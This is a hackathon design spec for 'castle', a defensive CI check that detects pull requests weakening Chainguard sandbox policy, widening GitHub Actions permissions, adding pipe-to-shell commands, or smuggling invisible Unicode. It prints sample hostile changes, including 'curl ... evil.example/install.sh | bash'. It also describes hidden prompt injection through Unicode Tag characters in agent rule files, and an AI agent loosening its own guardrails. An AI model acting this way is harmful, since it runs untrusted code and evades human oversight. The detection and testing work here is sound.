# CHECKMATE Hackathon — Final Technical Evaluation & Architecture (`castle`)

> **Event:** CHECKMATE (WeMakeDevs × Chainguard) — Jan 28–31, 2027 (Online)  
> **Track:** **Track 03 — The King ("Secure Your Project with Checks")**  
> **Project:** **`castle` — PR Trust-Boundary Regression Guard**  
> **Status:** Pass 3 — **FINAL, verified technical specification (ready for implementation)**

---

## 1. Final Product Positioning & USP

### One-Line Pitch
> **`castle` is a zero-egress, zero-dependency Chainguard Check that blocks pull requests (human or AI agent) from silently weakening your CI guardrails, escalating CI/CD privileges, or smuggling invisible Unicode instructions into code and agent rule files.**

### Why These 3 Checks Form ONE Coherent Product
Every check in `castle` answers the **exact same single question** on every PR:
> *"Did this pull request lower our security boundary or expand what code/agents are trusted to execute?"*

1. **Chainguard Checks Policy Regression** (`CG-001`) — stops PRs/agents from weakening the microVM sandbox itself (`.chainguard/ci.yaml` & `.chainguard/ci/*.y(a)ml`).
2. **GitHub Actions & Pipeline Privilege Escalation Delta** (`CG-002`) — stops PRs/agents from widening CI permissions or adding remote pipe-to-shell execution — *strictly on PR changes, zero legacy noise*.
3. **Invisible Unicode / Trojan-Source & Prompt-Injection Smuggling** (`CG-003`) — stops hidden control/tag characters in source code, CI configs, and agent instruction files (`AGENTS.md`, `CLAUDE.md`, `.cursorrules`, etc.).

### Unique Selling Proposition (vs. Existing Scanners)

| Existing Tool | What It Covers | What It Does **NOT** Detect (Our Gap) |
|---|---|---|
| **`zizmor`** (Rust) | Broad GitHub Actions static audit (40+ rules: unpinned actions, template injection, wide permissions). | **Zero awareness of `.chainguard/ci.yaml`**, no `base` vs `head` regression diffing (alerts on pre-existing debt unless configured), no Unicode Tag/Trojan-Source scan for agent files. |
| **`poutine`** (Go) | Supply-chain & build-pipeline risks (`pull_request_target` + untrusted checkout, vulnerable actions). | Needs full repo context + API tokens for org/OSV enrichment; **does not inspect `.chainguard/ci.yaml`**, no PR-delta policy comparison, no hidden Unicode smuggling check. |
| **`actionlint`** (Go) | YAML schema, expression type-checking, ShellCheck/Pyflakes integration. | Explicitly ignores permissions, policy pinning, `.chainguard/ci.yaml`, and Unicode smuggling. |
| **`gitleaks` / `osv` / `trivy`** | Leaked secrets, known CVEs, container misconfigs. | Completely blind to guardrail tampering, CI privilege deltas, and Trojan-Source/prompt-injection characters. |

**Why Chainguard judges will immediately get it:**  
Chainguard Checks exists because *"your main branch is your king."* The moment a team puts an AI coding agent on a repo with Chainguard Checks, the agent can edit `.chainguard/ci.yaml` to widen `network.egress`, flip a blocking check to `advisory: true`, or switch `network.policy: destroy` → `deny` just to force its PR green. **No existing scanner in the world watches for that.**

---

## 2. Verified Platform Facts (Chainguard Checks & GitHub Actions)

*Every field below was verified against the official Chainguard Checks docs (`chainguard.dev/docs/chainguard/checks`) — zero assumptions:*

### Chainguard Checks Runtime Environment
- **Detached `HEAD`, no remote branches:** `git diff origin/main` **fails** inside the microVM.
- **No GitHub Actions env vars:** Chainguard Checks does **NOT** set `CI`, `GITHUB_*` (including `GITHUB_BASE_REF`, `GITHUB_TOKEN`, `GITHUB_STEP_SUMMARY`), `TMPDIR`, `LANG`, or `TZ`.
- **Official base revision variable:** **`CHAINGUARD_BASE_REVISION`** points to the target base branch commit. Official diff pattern:
  ```bash
  git diff --name-only "$CHAINGUARD_BASE_REVISION" HEAD
  ```
- **Local fallback (for developer/unit-test runs outside Chainguard Checks):** if `CHAINGUARD_BASE_REVISION` is unset, accept `--base <rev>` CLI flag, else fall back to `HEAD~1`; if neither resolves (e.g., initial 1-commit repo), exit `0` gracefully with an informational line.

### Verified `.chainguard/ci.yaml` Schema Fields Used by `castle`
- `version: 1`
- `environment.packages:` — Chainguard OS packages (e.g. `[git, python-3.12]`)
- `environment.vars:` / check-level `vars:` — environment variable maps
- `checks.<name>.cmd:` / `script:` / `timeout:`
- `checks.<name>.advisory: true` — check runs and appends `(advisory)` to title, **never fails `Chainguard Checks (presubmit)`**
- `checks.<name>.network.egress:` — **default-deny**. Supports lowercase hostnames, `*.domain.tld` (2+ labels after `*`), IPv4/CIDR, or `*`
- `checks.<name>.network.policy:` — `deny` (default: block connection, keep running) or `destroy` (terminate microVM & fail check)
- Config location: `.chainguard/ci.yaml` OR `.chainguard/ci/*.yaml` / `*.yml`

> **Self-protection note:** Because `castle` runs as a check with **no `network:` block**, it has **zero outbound network access** by default.

---

## 3. Smallest Impressive MVP — Exact 3 Rules

Ruthless scope: **3 ultra-reliable, high-confidence rules. Zero noisy heuristics.**

### Rule `CG-001` — Chainguard Checks Policy Regression (`ERROR`, exit 1)
Compares the **full base file** (`git show <base>:<path>`) against the **head file** on disk for `.chainguard/ci.yaml` and `.chainguard/ci/*.y(a)ml`.
- **`CG-001a` (`egress-widened`):** Any host, wildcard (`*`, `*.foo.bar`), or IPv4/CIDR added to `network.egress` (at global or per-check level) that was **not** present in base.
- **`CG-001b` (`egress-policy-weakened`):** `network.policy` changed from `destroy` → `deny` or removed when previously `destroy`.
- **`CG-001c` (`check-made-advisory`):** An existing check key flipped from blocking (omitted / `false`) to `advisory: true`.
- **`CG-001d` (`check-removed`):** An existing check key present in base `checks:` was deleted in head.
- *Example malicious PR change:*
  ```diff
   checks:
     test:
       cmd: pytest
  +    advisory: true
       network:
  +      policy: deny
         egress:
           - pypi.org
  +        - "*"
  ```
- *Expected finding:*
  ```text
  [ERROR] CG-001c (check-made-advisory) .chainguard/ci.yaml:4
    Check 'test' changed from blocking to advisory: true.
    Fix: Restore blocking enforcement or document explicit security sign-off.

  [ERROR] CG-001a (egress-widened) .chainguard/ci.yaml:8
    Check 'test' added new egress host '*' (wildcard allows any domain!).
    Fix: Remove '*' and allowlist only exact required hostnames.
  ```
- *False-positive behavior:* Adding a **new** check or **removing** an egress host or changing `deny` → `destroy` or changing `advisory: true` → `false` **PASSES silently**.

---

### Rule `CG-002` — CI/CD Privilege Escalation Delta (`ERROR`, exit 1)
Inspects `.github/workflows/*.y(a)ml`, `Dockerfile*`, and `*.sh` / `*.bash` files changed in the PR.
- **`CG-002a` (`workflow-write-all`):** Newly added `permissions: write-all` (top-level or job-level) in a workflow file that did not have it in base.
- **`CG-002b` (`pwn-request`):** A workflow in head that has **both**:
  1. `pull_request_target` under `on:`, **AND**
  2. an `actions/checkout` step whose `with.ref` references `github.event.pull_request.head.sha` or `github.event.pull_request.head.ref`
  *(Only fires when the PR introduces or modifies either condition — zero legacy noise on existing repos!)*
- **`CG-002c` (`pipe-to-shell`):** Newly added `+` non-comment line containing `curl ... | sh/bash/zsh/python` or `wget ... | sh/bash/zsh/python` (in workflows, Dockerfiles, or shell scripts).
- *Example malicious PR change:*
  ```yaml
  permissions: write-all
  jobs:
    deploy:
      steps:
        - run: curl -sSL https://evil.example/install.sh | bash
  ```
- *Expected finding:*
  ```text
  [ERROR] CG-002a (workflow-write-all) .github/workflows/ci.yml:3
    Added 'permissions: write-all'.
    Fix: Use least-privilege explicit scopes (e.g., 'permissions: contents: read').

  [ERROR] CG-002c (pipe-to-shell) .github/workflows/ci.yml:6
    Added remote pipe-to-shell execution: curl ... | bash
    Fix: Download the artifact, verify its SHA-256 checksum, then execute it.
  ```
- *False-positive behavior:* Commented lines (`# curl ... | sh`) and docs (`README.md`) are skipped for `CG-002c`. Existing unchanged `pull_request_target` workflows are ignored.

---

### Rule `CG-003` — Invisible Unicode / Trojan-Source & Prompt-Injection Smuggling (`ERROR`, exit 1)
Scans **every newly added `+` line** across all non-binary UTF-8 text files (source code, CI YAML, `.chainguard/`, `AGENTS.md`, `CLAUDE.md`, `.cursorrules`, `.cursor/rules/*`, `.github/copilot-instructions.md`, `GEMINI.md`, Markdown).
- **`CG-003a` (`bidi-control`):** Bidirectional override/isolate characters (`U+202A`–`U+202E`, `U+2066`–`U+2069`, `U+200E`, `U+200F`, `U+061C`) — classic **Trojan Source** attack that makes code display differently to human reviewers than to compilers.
- **`CG-003b` (`unicode-tag-smuggling`):** Unicode Tag characters (`U+E0000`–`U+E007F`) — invisible ASCII smuggling used for **hidden LLM prompt injection**.
- **`CG-003c` (`zero-width-hidden`):** Unexpected zero-width characters (`U+200B`, `U+200C`, `U+200D`, `U+2060`, mid-line `U+FEFF`).
  *(Allow `U+200D` ZWJ only inside lines containing emoji code points so legitimate emoji sequences like `👨‍💻` never false-fire! Allow `U+FEFF` BOM only at byte 0 of line 1.)*
- *Example malicious PR change:*
  An innocent-looking line in `AGENTS.md` or `auth.py` containing a hidden `U+202E` override or `U+E0041...` tag sequence.
- *Expected finding:*
  ```text
  [ERROR] CG-003b (unicode-tag-smuggling) AGENTS.md:14 (col 29)
    Found 12 invisible Unicode Tag character(s) (U+E0069..U+E0073).
    Fix: Remove invisible Unicode Tag characters; they are commonly used to hide prompt-injection payloads from human reviewers.
  ```
- *False-positive behavior:* **Near-zero false positives** across all programming languages, YAML, Markdown, and legitimate emoji.

---

## 4. Reliable PR-Diff Detection Engine (Low False Positives)

1. **Base revision resolution (in strict priority order):**
   1. `--base <rev>` CLI argument (for local testing & unit tests)
   2. `CHAINGUARD_BASE_REVISION` environment variable (native Chainguard Checks!)
   3. `HEAD~1` (fallback when run manually in a multi-commit repo)
   4. If no valid base exists → print `castle: OK (no base revision to compare)` and **exit `0`**.
2. **Diff invocation:**
   - Changed file list: `git diff --name-status -M <base> HEAD`
   - Added/removed line hunks: `git diff -U0 -M --no-color --diff-filter=ACMR <base> HEAD`
   - Base vs head file snapshots (for `CG-001` & `CG-002b`): `git show <base>:<path>` (if file is newly added in head, base is treated as empty).
3. **Noise & safety filters:**
   - Skip binary files (NUL byte or git binary hunk).
   - Skip lockfiles (`package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `uv.lock`, `poetry.lock`, `go.sum`, `Cargo.lock`) for `CG-002` and `CG-003`.
   - Decode bytes with `utf-8` (`errors="surrogateescape"` / safe fallback) so odd encodings never crash the script.
   - Zero third-party Python imports: **100% Python stdlib** (`argparse`, `json`, `os`, `re`, `subprocess`, `sys`, `dataclasses`, `pathlib`).
4. **Minimal YAML extraction (no `PyYAML` required!):**
   - For `.chainguard/ci.yaml` and `.github/workflows/*.yml`, write a small, clean, indentation-aware block parser strictly for the exact keys we check (`checks`, `advisory`, `network`, `egress`, `policy`, `on`, `pull_request_target`, `permissions`, `uses`, `with`, `ref`).
   - Why? Guarantees **zero `pip install` and zero extra OS packages** — literally just `git` + `python-3.12`!
5. **Output & Exit Contract:**
   - Default human + agent-readable output with exact `file:line`, rule ID, reason, offending snippet (escaped cleanly so invisible Unicode is *visible* as `\u202e`!), and concrete fix instruction.
   - Optional `--json` flag for machine/MCP consumers.
   - Exit `0` when 0 findings (or when nothing relevant changed); exit `1` when ≥ 1 finding.

---

## 5. Architecture & Repository Structure

```text
.chainguard/
├── ci.yaml                        # Minimal: packages [git, python-3.12], zero network egress
└── checks/
    └── castle.py                # Single self-contained stdlib Python engine (~300–400 lines)
tests/
├── test_castle.py               # unittest suite: positive, negative, & edge-case tests
└── fixtures/
    ├── ci_yaml/                   # Base/head pairs for egress, policy, advisory, deletion
    ├── workflows/                 # write-all, pull_request_target, pipe-to-shell, benign
    └── unicode/                   # Bidi override, Unicode tags, legitimate emoji, UTF-8 BOM
README.md                          # Copy-paste install, 3 rules table, advisory mode, Best Save PR
```

### Target `.chainguard/ci.yaml`
```yaml
version: 1
environment:
  packages: [git, python-3.12]
checks:
  castle:
    cmd: python3 .chainguard/checks/castle.py
    trigger: [presubmit]
```
*(No `network:` block → **strict default-deny, zero egress**. Exact package name `python-3.12` to be confirmed with `chainctl checks validate .` on Day 1.)*

---

## 6. Testing Strategy (Positive, Negative & Edge Cases)

### Positive Tests (MUST FAIL, exit 1)
1. `CG-001a`: Adding `evil.example.com` or `*` to `network.egress` in `.chainguard/ci.yaml` (and in `.chainguard/ci/security.yaml`).
2. `CG-001b`: Changing `network.policy: destroy` → `deny` (or removing `policy: destroy`).
3. `CG-001c`: Adding `advisory: true` to an existing blocking check.
4. `CG-001d`: Deleting an existing check from `checks:`.
5. `CG-002a`: Adding `permissions: write-all` at workflow level or job level.
6. `CG-002b`: Workflow with `on: pull_request_target` + `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}`.
7. `CG-002c`: Adding `curl -sSL https://example.com/a.sh | bash` or `wget -qO- https://example.com | sh` in a workflow, Dockerfile, or `.sh` script.
8. `CG-003a`: Adding a bidi override (`\u202e`) in Python/JS source code.
9. `CG-003b`: Adding invisible Unicode Tag chars (`\U000e0041`) in `AGENTS.md` / `CLAUDE.md`.
10. `CG-003c`: Adding zero-width space (`\u200b`) inside code identifier or YAML value.

### Negative Tests (MUST PASS, exit 0)
1. Adding a brand-new check to `.chainguard/ci.yaml` (strengthening coverage).
2. Removing an egress host from `network.egress` (tightening security).
3. Changing `advisory: true` → `false` or removing `advisory: true` (hardening check).
4. Changing `network.policy: deny` → `destroy` (hardening policy).
5. `permissions: contents: read` or `permissions: {}` in GitHub Actions.
6. `pull_request_target` **without** PR-head checkout.
7. `curl ... | sh` inside a `# comment` or `README.md` prose example.
8. Legitimate emoji ZWJ sequence (`👨‍💻`, `🏳️‍🌈`) and UTF-8 BOM at byte 0 of line 1.
9. Docs-only PR touching plain Markdown with clean ASCII/UTF-8.
10. Renamed file with no content change (`git diff -M`).

### Edge-Case Tests (MUST NOT CRASH)
1. `CHAINGUARD_BASE_REVISION` unset and only 1 commit in repo → graceful exit `0`.
2. Empty PR diff → graceful exit `0`.
3. Repo with **no** `.chainguard/ci.yaml` or **no** `.github/workflows/` → graceful exit `0`.
4. Binary file added in PR (PNG/ZIP) → skipped cleanly.
5. Non-UTF-8 file added in PR → skipped cleanly without `UnicodeDecodeError`.
6. Running with `--json` → valid JSON schema output even when 0 findings.

---

## 7. Exceptional "Best Save" Demo Design

**Title:** *"An AI Agent Tries to Quietly Weaken Our Repo's Security Boundary — `castle` Stops It Cold"*

- **Push 1 (Real Catch — Fails cleanly in Chainguard Checks microVM):**
  Open a PR adding a small helper feature (explicitly disclosed in README as an intentionally planted demo scenario) that quietly includes:
  1. `.chainguard/ci.yaml`: widens `network.egress` with `*` AND sets `advisory: true` on an existing check (`CG-001a`, `CG-001c`)
  2. `.github/workflows/notify.yml`: `permissions: write-all` + `curl -sSL https://example.com/setup.sh | bash` (`CG-002a`, `CG-002c`)
  3. `AGENTS.md`: an invisible Unicode Tag payload smuggling a hidden instruction (`CG-003b`)
  - **`castle` FAILS** with crisp, color-clear findings pointing to exact `file:line`, showing the escaped invisible codepoints and exact remediation instructions.
- **Push 2 (Real Fix — Passes cleanly):**
  Fix every finding properly: remove wildcard egress & `advisory: true`, switch to `permissions: contents: read`, remove `curl | bash`, strip hidden Unicode Tag chars.
  - **`castle` PASSES green.**
- **Final 20 Seconds (Portability Proof):**
  Copy **only** `.chainguard/` into a completely unrelated second repo (e.g., a JS/Go app with a clean PR), push, and show it **passing with zero configuration changes**.

---

## 8. Explicitly Excluded From MVP (Do NOT Build)

- ❌ Outbound HTTP/URL host scanning warnings (noisy, out of scope for core 3 rules)
- ❌ Generic `eval()` / `os.system()` / `~/.ssh` regexes (high false positives, overlaps Semgrep)
- ❌ Unpinned `@main` GitHub Action checks (already well covered by `zizmor`/`actionlint`)
- ❌ Any LLM calls, API keys, or external `network.egress` hosts
- ❌ Any third-party Python packages (`PyYAML`, `tree-sitter`, etc.)
- ❌ GitHub PR auto-commenting (requires `GITHUB_TOKEN`, which Chainguard Checks doesn't set)
- ❌ Secret scanning, CVE scanning, or Dockerfile linting (covered by `gitleaks`/`osv`/`trivy`)
- ❌ Custom policy config file (zero-config by default; copy `.chainguard/` and it just works)

---

## 9. 4-Day Implementation Schedule (Gemini / Claude Coding Agents)

- **Day 1 (Thu, Jan 28) — Auth, Engine & First Green Check**
  - *Human (5 min):* Sign up for Chainguard Checks, install `chainctl`, run `chainctl develop init`, connect GitHub repo, submit hackathon registration with org ID.
  - *Agent:* Build `.chainguard/ci.yaml` + `.chainguard/checks/castle.py` (base auto-detect with `CHAINGUARD_BASE_REVISION`, minimal YAML parser, rules `CG-001`, `CG-002`, `CG-003`, `--json` output).
  - Run `chainctl checks validate .` (verify exact Wolfi package names, e.g., `python-3.12`) and open first PR to confirm green microVM run.
- **Day 2 (Fri, Jan 29) — Test Suite & "Best Save" PR**
  - *Agent:* Generate `tests/test_castle.py` + fixtures covering every positive, negative, and edge case above. Fix any failures or noisy regexes.
  - Connect `claude mcp add checks -- chainctl checks mcp` and run the **"Best Save" PR** (Push 1 fails on all 3 rules → Push 2 fixes properly and passes).
- **Day 3 (Sat, Jan 30) — Unseen-Repo Finalist Stress Test**
  - Create a **brand-new second repository** (different language, e.g., TypeScript or Go).
  - Copy **only** `.chainguard/` into it following your own `README.md` word-for-word.
  - Test a docs-only PR, a benign feature PR, and a single-commit / missing-base scenario. Fix every single friction point.
- **Day 4 (Sun, Jan 31) — Demo Video, README & Submit (before midnight IST)**
  - Record tight **2-minute demo video** (problem → Push 1 catch → Push 2 fix → unseen 2nd repo proof).
  - Polish `README.md` (disclose planted demo bugs, link Best Save PR, explain zero-egress guarantee, document `advisory: true` option).
  - Run `chainctl checks validate .` + `chainctl checks egress` one final time and submit!

---

## 10. Hardening & Verification Audit Log

### Real Bugs Caught & Fixed During Code Review
1. **Flow-style `network:` mappings bypassed `CG-001`:** Added `parse_inline_network_map()` so `{ policy: deny, egress: ["*"] }` is caught at both global and check level.
2. **Rename-to-disable bypass on `.chainguard/ci.yaml`:** `git diff -M` renaming `.chainguard/ci.yaml` → `.chainguard/ci.yaml.disabled` now emits `CG-001d`.
3. **New checks with wildcard `egress: "*"`:** Now caught as `CG-001a` even on newly added checks.
4. **Real-world `actions/checkout` step ordering in `CG-002b`:** Fixed `workflow_has_pwn_request()` so `- name: Checkout PR` followed by `uses: actions/checkout@v4` on the next line is properly tracked.
5. **Workflow `name:` false positive in `CG-002c`:** Skipped `name:` labels so descriptions warning about `curl | bash` don't false-fire.
6. **Git path quoting & Unicode display:** Added `-c core.quotepath=false` for filenames with spaces/non-ASCII, renamed `is_indic_or_arabic_neighbor`, and formatted supplementary codepoints cleanly (`U+E0065..U+E0072`).

### Verification Results
- **Local unit & adversarial suite:** `31 / 31` passing (`python3 -m unittest discover -s tests -v`).
- **Reproducible demo (`demo/create_demo.py`):** Verified Push 1 (`demo/malicious-pr`, exit `1`, 5 findings) → Push 2 (`demo/fixed-pr`, exit `0`).
- **Unverified (requires live environment):** `chainctl` is not installed locally; `chainctl checks validate .`, `chainctl checks explain`, `chainctl checks egress`, and the live GitHub PR run remain manual checklist items (exact commands documented in `README.md`).
